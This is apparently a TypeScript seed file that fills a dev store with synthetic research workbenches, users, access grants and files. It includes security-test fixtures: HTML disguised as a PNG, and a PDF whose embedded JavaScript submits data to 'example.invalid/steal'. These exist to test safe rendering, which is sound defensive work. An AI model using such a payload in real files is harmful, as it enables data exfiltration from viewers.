import { DEV_SEED } from "@arp/shared-types";
import { Store } from "./store.ts";
import { HOSTILE_HTML, HOSTILE_MARKDOWN as SAMPLE_MD, HOSTILE_SVG, XSS_MARKER, makePdf, makePng } from "./fixtures.ts";
export { HOSTILE_HTML, HOSTILE_SVG, XSS_MARKER, makePdf, makePng };

/** Synthetic seed data (v0.2 dev rule 12). Includes the AC-05 hostile fixtures. */

const SAMPLE_CSV = `sample_id,temperature_c,viscosity_pa_s,flow_time_s
S-001,90,0.42,31.2
S-002,95,0.37,28.9
S-003,100,0.33,26.1
S-004,105,0.29,24.4
S-005,110,0.26,22.8
`;

const PROCESS_FLOW_MD = `# Underfill process flow (synthetic)

\`\`\`mermaid
flowchart LR
  A[Dispense] --> B[Capillary flow]
  B --> C{Voids?}
  C -- no --> D[Cure at 150 °C]
  C -- yes --> A
\`\`\`
`;


const REFLOW_MD = `# Reflow profile (synthetic)

1. Preheat to 150 °C over 90 s.
2. Peak at 245 °C for 20 s.
`;

const MATERIALS_CSV = `material,cte_ppm_per_k,modulus_gpa
underfill-A,28,9.1
underfill-B,32,7.4
`;

export interface SeedIds {
  researcher: string;
  outsider: string;
  ap6: string;
  ap3: string;
  methods: string;
}

export function seed(store: Store): SeedIds {
  // Fixed IDs shared with the real API's dev seed, so the web app can mix both backends (ticket 09).
  const { users: U, workbenches: W } = DEV_SEED;
  const researcher = store.addUser(U.researcher.displayName, false, U.researcher.id);
  const outsider = store.addUser(U.outsider.displayName, false, U.outsider.id);

  const ap6 = store.createWorkbench(researcher, W.ap6.name, W.ap6.id).id;
  store.writeFile(researcher, ap6, "/data/sample.csv", Buffer.from(SAMPLE_CSV));
  store.writeFile(researcher, ap6, "/notes/readme.md", Buffer.from(SAMPLE_MD));
  store.writeFile(researcher, ap6, "/notes/process-flow.md", Buffer.from(PROCESS_FLOW_MD));
  store.writeFile(researcher, ap6, "/reports/hostile.html", Buffer.from(HOSTILE_HTML));
  store.writeFile(researcher, ap6, "/figures/hostile.svg", Buffer.from(HOSTILE_SVG));
  store.writeFile(researcher, ap6, "/figures/chart.png", makePng(64, 40, [79, 124, 172]));
  // HTML disguised as a PNG: sniffing must refuse to treat it as an image (AC-05).
  store.writeFile(researcher, ap6, "/figures/disguised.png", Buffer.from(HOSTILE_HTML));
  store.writeFile(researcher, ap6, "/reports/summary.pdf", makePdf("Synthetic underfill summary"));
  // A PDF whose OpenAction runs JavaScript (AC-05): PDF.js renders it with scripting disabled.
  store.writeFile(researcher, ap6, "/reports/hostile.pdf", makePdf("Hostile PDF fixture", `app.alert('${XSS_MARKER}'); this.submitForm('https://example.invalid/steal');`));

  // A workbench the researcher is NOT a member of (AC-01 / AC-17 negative cases).
  const ap3 = store.createWorkbench(outsider, W.ap3.name, W.ap3.id).id;
  store.writeFile(outsider, ap3, "/data/confidential.csv", Buffer.from("id,value\n1,42\n"));

  // A workbench where the researcher is only a viewer (role-matrix cases: can't rename or write).
  const methods = store.createWorkbench(outsider, W.methods.name, W.methods.id).id;
  store.addMember(methods, researcher, "viewer");
  store.writeFile(outsider, methods, "/protocols/reflow-profile.md", Buffer.from(REFLOW_MD));

  // Read-only grants into CoWoS-AP6 from a workbench the researcher can't open (PR-5.9, ADR-009).
  const sharedFile = store.writeFile(outsider, ap3, "/reference/material-properties.csv", Buffer.from(MATERIALS_CSV));
  store.addGrant(ap3, { type: "file", id: sharedFile.file_id! }, { type: "workbench", id: ap6 }, outsider);
  store.writeFile(outsider, ap3, "/standards/jedec-notes.txt", Buffer.from("Synthetic standards notes.\n"));
  store.addGrant(ap3, { type: "folder", id: store.ensureFolderPath(ap3, "standards") }, { type: "workbench", id: ap6 }, outsider);

  // A past chat with every transcript entry kind, including an interrupted, repaired turn (PR-3.5a).
  store.chat.seedPastSession(researcher, ap6);

  return { researcher, outsider, ap6, ap3, methods };
}
